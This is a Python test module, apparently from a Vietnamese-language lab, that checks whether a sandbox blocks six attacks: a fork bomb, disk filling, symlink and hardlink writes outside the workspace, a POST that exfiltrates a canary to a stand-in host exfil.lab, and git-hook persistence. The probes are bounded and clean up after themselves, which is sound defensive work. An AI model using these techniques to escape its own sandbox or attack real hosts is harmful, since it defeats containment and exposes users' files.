"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import sys
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
REPO = os.environ.get("D24_REPO", os.path.abspath("."))   # thư mục gốc repo (chứa .git)


def _why(probe: str, e: BaseException) -> None:
    """Ghi lý do thất bại THẬT (errno / HTTP code) ra stderr, để kiểm định "blocked" (Assignment 3.4).

    In ra stderr chứ không vào JSON, để stdout vẫn đúng định dạng asr.py đọc.
    """
    if isinstance(e, urllib.error.HTTPError):
        detail = f"HTTPError {e.code} {e.reason}"
    elif isinstance(e, urllib.error.URLError):
        inner = e.reason
        code = getattr(inner, "errno", None)
        detail = f"URLError {type(inner).__name__} errno={code} {inner}"
    else:
        code = getattr(e, "errno", None)
        detail = f"{type(e).__name__} errno={errno.errorcode.get(code, code)} {e}"
    print(f"[{probe}] {detail}", file=sys.stderr, flush=True)


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        _why(f"fork_bomb after {len(procs)} procs", e)
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        _why(f"disk_fill path={path}", e)
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as e:
        _why(f"{make_link.__name__} {link} -> {OUTSIDE}", e)
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except OSError as e:
        _why(f"exfiltration url={EXFIL_URL}", e)
        return "blocked"


def git_hook_probe() -> str:
    """Probe thứ 6 · persistence: cài file vào .git/hooks của repo (NGOÀI vùng ghi workspace).

    Kẻ tấn công ghi được vào .git/hooks thì code của nó chạy NGOÀI sandbox ở lần `git commit` sau
    của người dùng: sandbox chỉ còn tác dụng trong phiên này. Kỳ vọng: .git nằm ngoài allowWrite → bị
    từ chối.

    An toàn khi lỡ chạy ngoài sandbox:
    - tên file riêng `d24-probe-<pid>`, KHÔNG phải tên hook git sẽ chạy (pre-commit, post-checkout...);
    - O_EXCL: không bao giờ ghi đè file có sẵn;
    - nội dung chỉ là comment, không thực thi; file bị xóa trong finally; ghi đúng 1 lần, vài chục byte.

    Chỉ tính "blocked" khi gặp đúng loại lỗi mà lớp phòng thủ tạo ra:
    EROFS (bind mount read-only của bubblewrap / docker :ro), EPERM (Seatbelt macOS), EACCES (quyền).
    Không có .git, hay mọi lỗi khác → "error: ...", asr.py tính là lọt (không có blocked giả).
    """
    hooks = os.path.join(REPO, ".git", "hooks")
    if not os.path.isdir(hooks):
        return f"error: không thấy {hooks} — probe không đo được gì (đặt D24_REPO)"
    path = os.path.join(hooks, f"d24-probe-{os.getpid()}")
    created = False
    try:
        fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o644)
        created = True
        with os.fdopen(fd, "w") as f:
            f.write("#!/bin/sh\n# d24 git_hook_probe: vô hại, sẽ bị xóa ngay\n")
        return "LEAKED"
    except OSError as e:
        _why(f"git_hook path={path}", e)
        if e.errno in (errno.EROFS, errno.EPERM, errno.EACCES):
            return "blocked"
        return f"error: {e}"
    finally:
        if created and os.path.exists(path):
            os.remove(path)
